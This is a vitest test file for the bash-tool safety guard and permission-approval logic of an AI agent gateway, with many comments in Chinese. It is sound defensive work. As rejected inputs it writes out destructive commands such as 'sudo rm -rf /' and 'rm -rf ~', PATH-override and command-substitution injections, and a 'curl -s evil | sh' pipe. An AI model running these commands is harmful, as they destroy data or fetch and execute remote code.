import { mkdir, mkdtemp, readFile, rm, writeFile } from 'node:fs/promises';
import { tmpdir } from 'node:os';
import path from 'node:path';
import { afterAll, beforeAll, describe, expect, it, vi } from 'vitest';

const SESSION_WORKSPACE_ID = 'session-with-workspace';
let sessionWorkspaceDir = '';

// `bash-tools.ts` transitively pulls in `db.ts` for `WORKSPACE_ROOT`, and
// `db.ts` imports `node:sqlite` at module load. Vite (vitest's bundler)
// cannot resolve the `node:` protocol during transform, so we stub the
// whole module here. The same pattern is used in
// `v2-runtime-effect-bridge.test.ts` and `v2-runtime-boot.test.ts`.
vi.mock('../../infra/db.js', () => ({
  WORKSPACE_ROOT: tmpdir(),
  WORKSPACE_ROOTS: [tmpdir()],
  WORKSPACE_ACCESS_MODE: 'unrestricted' as const,
  WORKSPACE_ACCESS_RESTRICTED: false,
  WORKSPACE_BROWSER_ROOT: '/',
  sqliteAll: vi.fn(() => []),
  sqliteGet: vi.fn((query: string, params?: unknown[]) => {
    if (params?.[0] === SESSION_WORKSPACE_ID) {
      return {
        metadata_json: JSON.stringify({ workingDirectory: sessionWorkspaceDir }),
        role_layer: null,
        team_parent_session_id: null,
        user_id: 'test-user',
      };
    }
    if (query.includes('role_layer') && query.includes('team_parent_session_id')) {
      return {
        metadata_json: '{}',
        role_layer: 'executor',
        team_parent_session_id: null,
        user_id: 'test-user',
      };
    }
    return undefined;
  }),
  sqliteRun: vi.fn(),
  sqliteTransaction: vi.fn((fn: () => unknown) => fn()),
}));

const {
  assertSafeShellCommand,
  bashToolDefinition,
  buildBashPermissionScope,
  buildBenignExitHint,
  buildEsmRequireHint,
  buildShellCompatibilityHint,
  buildSuppressedStderrHint,
  deriveBashDescription,
  isBenignExitOne,
  resolveShellChoiceForPlatform,
  resolveSignalExitCode,
  runBashCommand,
} = await import('../../tools/bash-tools.js');
const { buildBashApprovalPatterns, tokenizeCommand } = await import('../../tools/bash-arity.js');
const { listTruncationDirCandidates } = await import('../../tools/bash-output-truncator.js');

/**
 * Real-process integration tests for the bash tool. We don't mock spawn
 * because the whole point of the rewrite is the spawn / abort / timeout
 * orchestration; using the real shell is the only way to verify the
 * three-way termination race produces the expected `<bash_metadata>`
 * footers and exit kinds.
 *
 * All tests run in a tmp workdir so they don't pollute the workspace, and
 * each test uses a unique probe so output assertions don't collide if the
 * runner reuses the directory across runs.
 */
describe('bash-tools', () => {
  let workdir: string;
  let sessionSubdir: string;

  beforeAll(async () => {
    workdir = await mkdtemp(path.join(tmpdir(), 'openAwork-bash-test-'));
    sessionWorkspaceDir = await mkdtemp(path.join(tmpdir(), 'openAwork-bash-session-'));
    sessionSubdir = path.join(sessionWorkspaceDir, 'nested');
    await mkdir(sessionSubdir, { recursive: true });
  });

  afterAll(async () => {
    await rm(workdir, { recursive: true, force: true });
    await rm(sessionWorkspaceDir, { recursive: true, force: true });
  });

  describe('inputSchema', () => {
    it('accepts a minimal valid call (command + description)', () => {
      const parsed = bashToolDefinition.inputSchema.safeParse({
        command: 'echo hi',
        description: 'Prints hi',
      });
      expect(parsed.success).toBe(true);
    });

    it('rejects empty command', () => {
      const parsed = bashToolDefinition.inputSchema.safeParse({
        command: '',
        description: 'noop',
      });
      expect(parsed.success).toBe(false);
    });

    it('treats description as optional (OpenAWork compatibility)', () => {
      // OpenAWork relaxes opencode's `description: required` rule so
      // models that omit the field don't fail at the schema gate. The
      // missing field is later backfilled inside `runBashCommand` via
      // `deriveBashDescription`. See comments in bash-tools.ts.
      const parsed = bashToolDefinition.inputSchema.safeParse({
        command: 'echo hi',
      });
      expect(parsed.success).toBe(true);
      if (parsed.success) {
        expect(parsed.data.description).toBeUndefined();
      }
    });

    it('rejects non-positive timeout', () => {
      const parsed = bashToolDefinition.inputSchema.safeParse({
        command: 'echo hi',
        description: 'noop',
        timeout: -1,
      });
      expect(parsed.success).toBe(false);
    });

    it('rejects timeout above the hard ceiling', () => {
      const parsed = bashToolDefinition.inputSchema.safeParse({
        command: 'echo hi',
        description: 'noop',
        timeout: 60 * 60 * 1000, // 1h, above MAX_BASH_TIMEOUT_MS = 30min
      });
      expect(parsed.success).toBe(false);
    });
  });

  describe('deriveBashDescription', () => {
    it('produces a non-empty fallback for short commands', () => {
      expect(deriveBashDescription('ls')).toContain('ls');
      expect(deriveBashDescription('git status').length).toBeGreaterThan(0);
    });

    it('clips long single-line commands to a 50-char preview with an ellipsis', () => {
      const cmd = 'echo ' + 'x'.repeat(80);
      const out = deriveBashDescription(cmd);
      // The clipped form keeps the leading slice + ellipsis marker
      expect(out).toContain('…');
      // Total length stays bounded (50 char clip + a small wrapper)
      expect(out.length).toBeLessThan(80);
    });

    it('uses only the first line of a multi-line command for the preview', () => {
      const out = deriveBashDescription('git status\necho hidden');
      expect(out).toContain('git status');
      expect(out).not.toContain('hidden');
    });

    it('falls back to a generic phrase for an empty / whitespace-only command', () => {
      expect(deriveBashDescription('')).toBe('执行 bash 命令');
      expect(deriveBashDescription('   ')).toBe('执行 bash 命令');
    });
  });

  describe('shell selection', () => {
    it('Windows 默认优先使用 pwsh.exe，不跟随 Git Bash 风格的 SHELL 环境变量', () => {
      const choice = resolveShellChoiceForPlatform(
        'win32',
        {
          SHELL: '/usr/bin/bash',
        },
        {
          commandExists: (command) => command === 'pwsh.exe',
        },
      );

      expect(choice.shell).toBe('pwsh.exe');
      expect(choice.isPowerShell).toBe(true);
      expect(choice.name).toBe('pwsh.exe');
    });

    it('Windows 在找不到 pwsh.exe 时回退到 powershell.exe', () => {
      const choice = resolveShellChoiceForPlatform(
        'win32',
        {
          SHELL: '/usr/bin/bash',
        },
        {
          commandExists: () => false,
        },
      );

      expect(choice.shell).toBe('powershell.exe');
      expect(choice.isPowerShell).toBe(true);
      expect(choice.name).toBe('powershell.exe');
    });

    it('Windows 允许通过 OPENAWORK_WINDOWS_SHELL 显式覆盖默认 shell', () => {
      const choice = resolveShellChoiceForPlatform(
        'win32',
        {
          OPENAWORK_WINDOWS_SHELL: 'pwsh.exe',
          SHELL: '/usr/bin/bash',
        },
        {
          commandExists: () => false,
        },
      );

      expect(choice.shell).toBe('pwsh.exe');
      expect(choice.isPowerShell).toBe(true);
      expect(choice.name).toBe('pwsh.exe');
    });
  });

  describe('shell-aware safety pre-checks', () => {
    it('未知 shell 保留原始检查，不套用 POSIX 引号语义', () => {
      expect(() =>
        assertSafeShellCommand("echo 'literal `whoami`'", {
          isPowerShell: false,
          shellName: 'fish',
        }),
      ).toThrow(/Backtick/);
    });

    it.each([
      'bun -e \'const harness="patch-tool",mode="dark"; console.log(`http://127.0.0.1:5173/harness/${harness}.html?mode=${mode}`)\'',
      'node -e \'console.log("$(whoami)")\'',
      "printf '%s' 'literal `whoami` and $(whoami)'",
      "printf '%s' 'literal \\' '$(whoami)'",
    ])('允许单引号参数内的字面量：%s', (command) => {
      expect(() => assertSafeShellCommand(command, { isPowerShell: false })).not.toThrow();
    });

    it.each([
      'echo "`whoami`"',
      'echo "$(whoami)"',
      'echo "\'`whoami`\'"',
      'echo "\'$(whoami)\'"',
      "echo 'safe'`whoami`",
      "echo 'safe'$(whoami)",
      "echo \\'`whoami`",
      "echo \\'$(whoami)",
      "echo \\\\'safe'`whoami`",
      "echo \\\\'safe'$(whoami)",
      "echo $'escaped \\' quote'`whoami`",
      "echo $'escaped \\' quote'$(whoami)",
      'echo "$\'$(whoami)\'"',
      'echo "escaped \\"`whoami`',
      'echo "escaped \\"$(whoami)',
      'printf \'%s\' "${v:-"\'$(printf PROBE)\'"}"',
      'printf \'%s\' "${v:-"\'`printf PROBE`\'"}"',
      "printf '%s' $'a\\'$(printf PROBE) # '",
      "a['$(printf PROBE >&2; printf 0)']=x",
      "a['`printf PROBE >&2; printf 0`']=x",
    ])('仍拒绝引号或转义边界外的命令替换：%s', (command) => {
      expect(() => assertSafeShellCommand(command, { isPowerShell: false })).toThrow(
        /[Cc]ommand substitution/,
      );
    });

    it('允许 PowerShell 的变量子表达式', () => {
      expect(() =>
        assertSafeShellCommand('Write-Output "$($_.LineNumber)"', { isPowerShell: true }),
      ).not.toThrow();
    });

    it('允许 PowerShell 的命令子表达式', () => {
      expect(() =>
        assertSafeShellCommand('Write-Output "$(Get-Location).Path"', { isPowerShell: true }),
      ).not.toThrow();
    });

    it('允许 PowerShell 反引号转义（`t/`n/`"），不按 bash 命令替换拦截', () => {
      expect(() =>
        assertSafeShellCommand('Write-Output ("{0}`t{1}MB`tdur={2}" -f $_.Name, $sz, $d)', {
          isPowerShell: true,
        }),
      ).not.toThrow();
    });

    it('允许 PowerShell here-string / 多行脚本', () => {
      const hereString = [
        "@'",
        'from pathlib import Path',
        "print('ok')",
        "'@",
        ' | Set-Content -Encoding utf8 script.py',
      ].join('\n');
      expect(() => assertSafeShellCommand(hereString, { isPowerShell: true })).not.toThrow();
    });

    it('非 PowerShell 仍拒绝反引号命令替换与多行', () => {
      expect(() => assertSafeShellCommand('echo `whoami`', { isPowerShell: false })).toThrow(
        /Backtick/,
      );
      expect(() => assertSafeShellCommand('echo a\necho b', { isPowerShell: false })).toThrow(
        /Multi-line/,
      );
    });

    it('单引号内的换行是字面量数据，不按多行拦截', () => {
      // 现场：模型用 printf 把多行测试数据 / 多行提交信息写进文件时，换行落在
      // 单引号内属于数据；旧实现拿原始命令串匹配，连数据换行一并拒绝，把模型逼向
      // heredoc —— 而定界行本身就是换行，最后必然撞上同一条守卫。
      expect(() =>
        assertSafeShellCommand("printf '%s' 'line1\nline2'", { isPowerShell: false }),
      ).not.toThrow();
      expect(() =>
        assertSafeShellCommand("git commit -m 'subject\n\nbody'", { isPowerShell: false }),
      ).not.toThrow();
    });

    it('引号外的换行仍是命令分隔符，继续拦截', () => {
      expect(() => assertSafeShellCommand('echo a\necho b', { isPowerShell: false })).toThrow(
        /Multi-line/,
      );
      expect(() => assertSafeShellCommand("echo 'safe'\necho b", { isPowerShell: false })).toThrow(
        /Multi-line/,
      );
    });

    it('双引号内的换行仍按多行拦截（刻意保留的保守边界）', () => {
      // 屏蔽函数只覆盖单引号（与 sudo / 命令替换同口径）。放开双引号需要改共享的
      // maskShellSingleQuotedText，会同时放开 sudo 与命令替换，因此不在此处放宽。
      expect(() => assertSafeShellCommand('printf "a\nb"', { isPowerShell: false })).toThrow(
        /Multi-line/,
      );
    });

    it('仍然拒绝 bash 风格的命令替换', () => {
      expect(() => assertSafeShellCommand('echo $(whoami)', { isPowerShell: false })).toThrow(
        /Command substitution/,
      );
    });

    it.each([
      "printf '%s\\n' 'sudo rm -rf /' 'git status'",
      "printf '%s' 'run: sudo apt install -y curl'",
      "echo 'sudo' 'ls'",
      // 引号紧邻 `sudo` 时正则 `(?:^|\s)sudo(?:\s|$)` 本来就不匹配：它是 echo 的
      // 参数，不会执行。这条锁住「不因收紧守卫而误伤」。
      'echo "sudo ls"',
    ])('单引号内的 sudo 是字面量，不拦截：%s', (command) => {
      // 典型场景：模型用 printf 把测试数据（含 `sudo` 字样的预期输出/用例名）
      // 写进文件。单引号内不会执行，按执行拦截会逼它改成 heredoc，再撞多行守卫。
      expect(() => assertSafeShellCommand(command, { isPowerShell: false })).not.toThrow();
    });

    it.each(['sudo ls', 'echo hi; sudo ls', 'echo hi && sudo rm -rf /'])(
      '真实 sudo 调用仍拒绝：%s',
      (command) => {
        expect(() => assertSafeShellCommand(command, { isPowerShell: false })).toThrow(
          /sudo is not allowed/,
        );
      },
    );

    it.each([
      'echo PATH=$PATH',
      'echo "PATH=/tmp"',
      "printf '%s' 'PATH=/tmp'",
      'command -v cargo || true; echo PATH=$PATH',
    ])('普通参数中的 PATH= 不是环境覆盖，不拦截：%s', (command) => {
      expect(() => assertSafeShellCommand(command, { isPowerShell: false })).not.toThrow();
    });

    it.each([
      'PATH=/tmp ls',
      'echo hi && PATH=/tmp ls',
      'echo hi; PATH=/tmp ls',
      'export PATH=/tmp:$PATH',
      'env PATH=/tmp ls',
      'FOO=1 PATH=/tmp ls',
    ])('命令位置的 PATH= 仍拦截：%s', (command) => {
      expect(() => assertSafeShellCommand(command, { isPowerShell: false })).toThrow(
        /Environment variable overrides/,
      );
    });
  });

  describe('description template', () => {
    it('exposes opencode bash.txt template with placeholders resolved', () => {
      const description = bashToolDefinition.description;
      // 校验 bash.txt 模板已被正确加载（OpenAWork 已统一为中文模板，见
      // services/agent-gateway/src/bash.txt）。同时确保占位符已被替换，没有
      // 残留 `${...}` 标记。
      expect(description).toMatch(/在独立子进程中执行给定的 shell 命令/);
      expect(description).toMatch(/workdir/);
      expect(description).not.toMatch(/\$\{os\}/);
      expect(description).not.toMatch(/\$\{shell\}/);
      expect(description).not.toMatch(/\$\{maxLines\}/);
      expect(description).not.toMatch(/\$\{maxBytes\}/);
    });

    it('不示范会被守卫拒绝的写法（HEREDOC / 命令替换 / 换行）', () => {
      const description = bashToolDefinition.description;
      // 守卫拒绝实际命令替换与任何换行（见 DISALLOWED_PATTERNS），描述里就
      // 不能再教 HEREDOC 或 `$(cat <<'EOF' ...)`，否则模型照做必被拒。
      expect(description).not.toContain("<<'EOF'");
      expect(description).toContain('--body-file');
      expect(description).toContain('命令替换');
      expect(description).not.toContain('仅在引号字符串内允许换行');
    });
  });

  describe('buildBashPermissionScope', () => {
    it('anchors permission scope on command verb arity', () => {
      // `git checkout main` should produce `git checkout *` so the user
      // approving once covers `git checkout <any-branch>` thereafter.
      // Mirrors opencode's `BashArity.prefix(tokens).join(" ") + " *"`.
      expect(
        buildBashPermissionScope({
          command: 'git checkout main',
          description: 'switch branch',
        }),
      ).toBe('git checkout *');
    });

    it('重定向不参与 scope 的命令词推导', () => {
      expect(
        buildBashPermissionScope({
          command: 'git 2>/dev/null status',
          description: 'status',
        }),
      ).toBe('git *');
      expect(
        buildBashPermissionScope({
          command: './node_modules/.bin/tsc -p tsconfig.app.json --noEmit 2>&1 | tail -20',
          description: 'typecheck',
        }),
      ).toBe('./node_modules/.bin/tsc *');
    });

    it('管道命令属于多条语句，不再给出跨语句的裸前缀候选', () => {
      // `curl -s *` 会命中 `curl -s evil | sh`（`*` 带 `s` 标记、跨语句匹配），
      // 所以含管道 / `&&` / `;` 的命令一律只允许精确授权。
      expect(
        buildBashApprovalPatterns(
          'curl -s "https://news.google.com/rss?hl=zh-CN&gl=CN&ceid=CN:zh-Hans" | head -20',
        ),
      ).toEqual([]);
      // 单语句仍照常放宽。
      expect(buildBashApprovalPatterns('head -20')).toEqual(['head *']);
    });

    it('紧凑写的复合命令不生成跨语句的审批模式', () => {
      // 旧实现只取「第一个控制符之前」推导前缀，于是 `cd /a&&bun run test` 给出
      // `cd *`——而 `wildcardMatch('cd /x && rm -rf ~', 'cd *')` 为 `true`，
      // 批准一次就等于批准任意 `cd x && <任意命令>`。多语句命令现在一律无候选。
      expect(buildBashApprovalPatterns('git status&&git diff')).toEqual([]);
      expect(buildBashApprovalPatterns('cd /a&&bun run test')).toEqual([]);
    });

    it('重定向被切成独立 token，不会把写命令当成只读 cat', () => {
      // `cat foo>out` 只按空白切会得到 `['cat','foo>out']`，被
      // `parseReadOnlyGitBashCatCommand` 误判成「只读 cat」而免审批。
      expect(tokenizeCommand('cat foo>out')).toEqual(['cat', 'foo', '>', 'out']);
      expect(tokenizeCommand("grep -rn 'a>b' .")).toEqual(['grep', '-rn', 'a>b', '.']);
    });

    it('PowerShell 子表达式命令只允许精确 scope，不生成 wildcard 审批模式', () => {
      expect(
        buildBashApprovalPatterns(
          "Write-Output \"$($_.Path.Replace((Get-Location).Path + '\\\\', '')):$($_.LineNumber)\"",
        ),
      ).toEqual([]);
    });

    it('含换行的多行命令不生成 always-allow 通配，避免误批后续语句', () => {
      expect(
        buildBashApprovalPatterns(
          ['Get-ChildItem .', 'Remove-Item -Recurse C:\\Windows'].join('\n'),
        ),
      ).toEqual([]);
    });

    it('多语句命令一律不给候选（跨语句通配会放大授权）', () => {
      // 已知缺陷样本：`cd *` 能覆盖 `cd /tmp && rm -rf ~`。
      expect(buildBashApprovalPatterns('cd /tmp && rm -rf ~')).toEqual([]);
      expect(buildBashApprovalPatterns('a; b')).toEqual([]);
      // 但 `2>&1` 是重定向，不是语句边界：单语句命令仍应放宽。
      // 不断言具体前缀（arity 细节易漂），只锁「有候选且含首命令通配」。
      const redirected = buildBashApprovalPatterns('dotnet build x 2>&1');
      expect(redirected.length).toBeGreaterThan(0);
      expect(redirected).toContain('dotnet *');
    });

    it('单引号内的 $() 仍需逐次审批，但不再作废整条命令的放宽候选', () => {
      // **审批**仍逐次走：粗判（引号无关）把它当命令替换，因为 `bash -c 'echo $(id)'`
      // 证明内层 shell 会真的求值它，而 `sh -c` / `eval` / `xargs` / `find -exec`
      // 变体无穷，无法可靠静态判定「哪些字符串会被二次求值」——多要一次审批不会
      // 放宽权限，反过来才会。
      //
      // 但**放宽候选**由引号感知的判据决定：`$(` 在单引号里当前层不展开，按普通
      // 语句处理即可。一律退回「只认完整命令」会把同一行里完全无关的相邻语句
      // （`cd /a && node -e '…`…`…'` 的 `cd` 段）一起锁死——那是另一类缺陷。
      expect(buildBashApprovalPatterns("awk -F'\\\\' '{print $(NF-1)}'")).not.toEqual([]);
      // 不含 `$(` / 反引号的同类命令不受影响。
      expect(buildBashApprovalPatterns("awk -F'\\\\' '{print $NF}'")).not.toEqual([]);
    });
  });

  describe('buildShellCompatibilityHint', () => {
    const powershell51 = {
      shell: 'powershell.exe',
      isPowerShell: true,
      name: 'powershell.exe',
    };
    const pwsh = {
      shell: 'pwsh.exe',
      isPowerShell: true,
      name: 'pwsh.exe',
    };

    it('识别 PS 5.1 的 && 语法错误', () => {
      const hint = buildShellCompatibilityHint({
        cwd: 'C:\\work',
        output:
          "At line:1 char:10\r\n+ echo a && echo b\r\n+          ~~\r\nThe token '&&' is not a valid statement separator in this version.",
        shellChoice: powershell51,
      });
      expect(hint).toMatch(/不支持 '&&'/);
      expect(hint).toMatch(/OPENAWORK_WINDOWS_SHELL/);
    });

    it('仅在明确 ParserError 时提示，不把业务 stderr 当 shell 语法问题', () => {
      expect(
        buildShellCompatibilityHint({
          cwd: 'C:\\work',
          output: 'ParserError: failed to parse config.json\nUnexpected token at offset 12',
          shellChoice: powershell51,
        }),
      ).toBeNull();

      const realParser = buildShellCompatibilityHint({
        cwd: 'C:\\work',
        output: [
          'At line:1 char:20',
          "+ Write-Output 'abc",
          '+                    ~',
          "The string is missing the terminator: '.",
          '    + CategoryInfo          : ParserError: (:) [], ParentContainsErrorRecordException',
          '    + FullyQualifiedErrorId : TerminatorExpectedAtEndOfString',
        ].join('\r\n'),
        shellChoice: powershell51,
      });
      expect(realParser).toMatch(/PowerShell 语法错误/);
      expect(realParser).toMatch(/here-string/);
      expect(realParser).not.toMatch(/不支持 '&&'/);
    });

    it('pwsh 的 ParserError 提示不鼓励改用 PS 5.1 条件链', () => {
      const hint = buildShellCompatibilityHint({
        cwd: 'C:\\work',
        output: [
          'At line:1 char:5',
          '+ foo)',
          '+     ~',
          "Unexpected token ')' in expression or statement.",
          '    + CategoryInfo          : ParserError: (:) [], ParentContainsErrorRecordException',
          '    + FullyQualifiedErrorId : UnexpectedToken',
        ].join('\r\n'),
        shellChoice: pwsh,
      });
      expect(hint).toMatch(/pwsh\.exe/);
      expect(hint).toMatch(/&&/);
      expect(hint).not.toMatch(/PS 5\.1/);
    });

    it('Unix 命令不存在时指向专用工具，而不是让模型以为"项目里没有"', () => {
      const zh = buildShellCompatibilityHint({
        cwd: 'E:\\01.Projects\\EasyAI',
        output:
          "grep: 术语 'grep' 不会被识别为 cmdlet、函数、脚本文件或可执行程序的名称。\r\n请检查名称的拼写，如果包含路径，请确保路径正确。",
        shellChoice: powershell51,
      });
      expect(zh).toMatch(/grep/);
      expect(zh).toMatch(/PowerShell/);
      expect(zh).toMatch(/Grep/);
      expect(zh).toMatch(/Glob/);

      const en = buildShellCompatibilityHint({
        cwd: 'E:\\work',
        output: "'grep' is not recognized as an internal or external command",
        shellChoice: powershell51,
      });
      expect(en).toMatch(/grep/);
      expect(en).toMatch(/Select-String/);
    });

    it('2>/dev/null 被解析成 Out-File 写盘时给出 $null 替代', () => {
      const hint = buildShellCompatibilityHint({
        cwd: 'E:\\01.Projects\\EasyAI',
        output: [
          "Out-File: Could not find a part of the path 'E:\\dev\\null'.",
          "Out-File: Could not find a part of the path 'E:\\dev\\null'.",
        ].join('\r\n'),
        shellChoice: powershell51,
      });
      expect(hint).toMatch(/\/dev\/null/);
      expect(hint).toMatch(/2>\$null/);
    });

    it('裸 & 把命令丢进后台作业时提示改用分号', () => {
      const hint = buildShellCompatibilityHint({
        cwd: 'E:\\01.Projects\\EasyAI',
        output: [
          '',
          'Id    Name           PSJobTypeName  State     HasMoreData  Location     Command',
          '--    --             --         --       --          --          --',
          '1      Job1           BackgroundJob   Running    True        localhost    cd E:/work',
          '3      Job3           BackgroundJob   Running    True        localhost    echo "===DONE=== "',
        ].join('\r\n'),
        shellChoice: powershell51,
      });
      expect(hint).toMatch(/后台 Job/);
      expect(hint).toMatch(/;/);
      expect(hint).toMatch(/作业表/);
    });

    it('识别 MSYS 盘符路径 cd /e/... 被曲解成 E:\\e\\...', () => {
      const hint = buildShellCompatibilityHint({
        cwd: 'E:\\01.Projects\\EasyAI',
        command: 'cd /e/01.Projects/EasyAI/frontend/src && grep -rn foo .',
        output:
          'Set-Location: 找不到路径“E:\\e\\01.Projects\\EasyAI\\frontend\\src”，因为该路径不存在。',
        exitCode: 1,
        shellChoice: pwsh,
      });
      expect(hint).toContain('MSYS');
      expect(hint).toContain('E:\\e\\01.Projects\\EasyAI\\frontend\\src');
      expect(hint).toMatch(/workdir/);
    });

    it('Unix 短选项被当成 PowerShell 参数（ls -la）时给出命名参数对照', () => {
      const hint = buildShellCompatibilityHint({
        cwd: 'E:\\01.Projects\\EasyAI',
        command: 'ls -la frontend/src/components/PageTransition/',
        output: "Get-ChildItem: 找不到与参数名称 'la' 匹配的参数。",
        exitCode: 1,
        shellChoice: powershell51,
      });
      expect(hint).toMatch(/-la/);
      expect(hint).toMatch(/Get-ChildItem -Force/);
      expect(hint).toMatch(/Copy-Item -Recurse/);
    });

    it('识别 Measure-Object 参数集冲突', () => {
      const hint = buildShellCompatibilityHint({
        cwd: 'E:\\work',
        command: 'Get-ChildItem -Recurse *.ts | Select-String x | Measure-Object -Line -Sum',
        output: 'Measure-Object: 无法使用指定的命名参数解析参数集。',
        exitCode: 1,
        shellChoice: powershell51,
      });
      expect(hint).toMatch(/参数集/);
      expect(hint).toMatch(/Measure-Object -Line -Sum/);
    });

    it('识别 PS 5.1 精简 ParserError（无 CategoryInfo / FullyQualifiedErrorId）', () => {
      const hint = buildShellCompatibilityHint({
        cwd: 'E:\\01.Projects\\EasyAI',
        command: 'Select-String -Path frontend/src -Pattern "from \'x\'|from \\"y\\""',
        output: [
          'ParserError: ',
          'Line |',
          '   1 |  Select-String -Path frontend/src -Pattern "from \'x\'|from \\"y\\""',
          '     |    ~',
          '引用运算符后缺少属性名称。',
        ].join('\r\n'),
        exitCode: 1,
        shellChoice: powershell51,
      });
      expect(hint).toMatch(/语法错误/);
      expect(hint).toMatch(/反引号/);
    });

    it('非零退出但零输出时给出引号 / 转义排查方向', () => {
      const hint = buildShellCompatibilityHint({
        cwd: 'E:\\01.Projects\\EasyAI',
        command:
          'Select-String -Path frontend/package.json -Pattern "zustand|react\\"|framer-motion"',
        output: '',
        exitCode: 1,
        shellChoice: powershell51,
      });
      expect(hint).toMatch(/没有任何 stdout/);
      expect(hint).toMatch(/单引号/);
    });

    it('同一次调用踩多个坑时逐条给出（路径 + 命令不存在）', () => {
      const hint = buildShellCompatibilityHint({
        cwd: 'E:\\01.Projects\\EasyAI',
        command: 'cd /e/01.Projects/EasyAI/frontend/src && grep -rn foo .',
        output: [
          'Set-Location: 找不到路径“E:\\e\\01.Projects\\EasyAI\\frontend\\src”，因为该路径不存在。',
          "grep: 术语 'grep' 不会被识别为 cmdlet、函数、脚本文件或可执行程序的名称。",
        ].join('\r\n'),
        exitCode: 1,
        shellChoice: pwsh,
      });
      expect(hint).toContain('MSYS');
      expect(hint).toContain('找不到命令 grep');
    });

    it('Unix 选项被当成命令名时（find -name）指向真正的命令缺失', () => {
      const hint = buildShellCompatibilityHint({
        cwd: 'E:\\01.Projects\\EasyAI',
        command: 'find . -type f -name "*.ts"',
        output: "-name: 术语 '-name' 不会被识别为 cmdlet、函数、脚本文件或可执行程序的名称。",
        exitCode: 1,
        shellChoice: powershell51,
      });
      expect(hint).toMatch(/Unix 风格的选项/);
      expect(hint).toMatch(/Glob/);
    });

    it('非 PowerShell 环境不做任何 shell 兼容提示', () => {
      expect(
        buildShellCompatibilityHint({
          cwd: '/work',
          output: "grep: 术语 'grep' 不会被识别",
          shellChoice: { shell: '/bin/bash', isPowerShell: false, name: 'bash' },
        }),
      ).toBeNull();
    });
  });

  describe('buildSuppressedStderrHint', () => {
    it('退出码非零且命令抑制 stderr 时提示去掉重定向(du 权限/路径缺失场景)', () => {
      const hint = buildSuppressedStderrHint({
        command: 'du -sh /var/log /tmp /var/tmp /var/cache 2>/dev/null',
        exitCode: 1,
        kind: 'exit',
      });
      expect(hint).toMatch(/2>\/dev\/null/);
      expect(hint).toMatch(/退出码为 1/);
    });

    it('退出码为 0 时不提示', () => {
      expect(
        buildSuppressedStderrHint({
          command: 'du -sh /tmp 2>/dev/null',
          exitCode: 0,
          kind: 'exit',
        }),
      ).toBeNull();
    });

    it('未抑制 stderr 时不提示', () => {
      expect(
        buildSuppressedStderrHint({
          command: 'du -sh /var/log',
          exitCode: 1,
          kind: 'exit',
        }),
      ).toBeNull();
    });

    it('非正常退出(timeout / spawn_error)不提示,避免与既有的终止原因混淆', () => {
      expect(
        buildSuppressedStderrHint({
          command: 'sleep 10 2>/dev/null',
          exitCode: 1,
          kind: 'timeout',
        }),
      ).toBeNull();
      expect(
        buildSuppressedStderrHint({
          command: 'nosuchcmd 2>/dev/null',
          exitCode: 1,
          kind: 'spawn_error',
        }),
      ).toBeNull();
    });

    it('识别 PowerShell $null 与 cmd nul 两种空设备写法', () => {
      expect(
        buildSuppressedStderrHint({
          command: 'Get-Item C:\\nope 2>$null',
          exitCode: 1,
          kind: 'exit',
        }),
      ).not.toBeNull();
      expect(
        buildSuppressedStderrHint({
          command: 'dir C:\\nope 2>nul',
          exitCode: 1,
          kind: 'exit',
        }),
      ).not.toBeNull();
    });

    it('2>&1 只是合流而非抑制,不应提示', () => {
      expect(
        buildSuppressedStderrHint({
          command: 'du -sh /var/log 2>&1',
          exitCode: 1,
          kind: 'exit',
        }),
      ).toBeNull();
    });

    it('抑制只挂在无关的前置子命令上时不提示（退出码来自末尾的 curl）', () => {
      // 真实形态（2026-11-28 排障包）：`2>/dev/null` 属于 nslookup，非零退出码
      // 来自末尾的 curl（exit 6 = 域名解析失败）。按整串匹配会告诉模型「失败原因
      // 被丢弃」，而真正失败的那条命令的 stderr 根本没被抑制。
      expect(
        buildSuppressedStderrHint({
          command:
            'nslookup dl.google.com 127.0.0.1 2>/dev/null | head -2; echo "=== 实测 ==="; timeout 15 curl -s -o /dev/null -w "%{http_code}" https://dl.google.com/',
          exitCode: 6,
          kind: 'exit',
        }),
      ).toBeNull();
    });

    it('最后一段确实抑制了 stderr 时仍然提示（收窄不得变成漏报）', () => {
      expect(
        buildSuppressedStderrHint({
          command: 'ls /etc/netplan/; echo "---"; ls -la /etc/network/interfaces* 2>/dev/null',
          exitCode: 2,
          kind: 'exit',
        }),
      ).not.toBeNull();
    });

    it('退出码语义正常（grep 未匹配）时不与 benignExit 提示重复', () => {
      // 同一件事已由 `benignExit` 解释，再说「stderr 被丢弃」会互相抵消；
      // 互斥收在函数内，SSH 远端路径才不会因为漏写 else 而两句都发。
      expect(
        buildSuppressedStderrHint({
          command: 'grep -c "foo" notes.md 2>/dev/null',
          exitCode: 1,
          kind: 'exit',
        }),
      ).toBeNull();
    });
  });

  describe('buildEsmRequireHint', () => {
    // 与 Node 22 的真实输出同形：模型最容易只看到「命令失败」就去重试同一个写法。
    const nodeEsmError = [
      'file:///tmp/probe.js:1',
      "const fs = require('fs');",
      '           ^',
      '',
      'ReferenceError: require is not defined in ES module scope, you can use import instead',
      'This file is being treated as an ES module because it has a .js file extension and',
      'package.json contains "type": "module".',
    ].join('\n');

    it('命中 Node 的 ESM require 错误时给出 import / .cjs 的改法', () => {
      const hint = buildEsmRequireHint({
        output: nodeEsmError,
        exitCode: 1,
        kind: 'exit',
      });
      expect(hint).toContain('ES module');
      expect(hint).toContain('import');
      expect(hint).toContain('.cjs');
    });

    it('正常退出时不提示（输出里出现同样文案也不触发）', () => {
      expect(buildEsmRequireHint({ output: nodeEsmError, exitCode: 0, kind: 'exit' })).toBeNull();
    });

    it('超时 / 中止不提示，避免与既有的终止原因混淆', () => {
      expect(
        buildEsmRequireHint({ output: nodeEsmError, exitCode: 1, kind: 'timeout' }),
      ).toBeNull();
      expect(
        buildEsmRequireHint({ output: nodeEsmError, exitCode: 1, kind: 'aborted' }),
      ).toBeNull();
    });

    it('输出里没有该错误文案时不提示（不误伤普通非零退出）', () => {
      expect(
        buildEsmRequireHint({
          output: 'grep: nope.ts: No such file or directory',
          exitCode: 2,
          kind: 'exit',
        }),
      ).toBeNull();
    });
  });

  describe('buildBenignExitHint', () => {
    it.each([
      ['grep -q foo file.txt', 'grep 无匹配'],
      ['rg foo src', 'rg 无匹配'],
      ['git grep foo', 'git grep 无匹配'],
      ['git diff --exit-code', 'git diff 有差异'],
      ['git diff --cached --quiet', 'git diff 有差异'],
      ['cd /tmp && diff a.txt b.txt', '链式命令中的 diff'],
    ])('%s 的退出码 1 给出未匹配/有差异提示（%s）', (command) => {
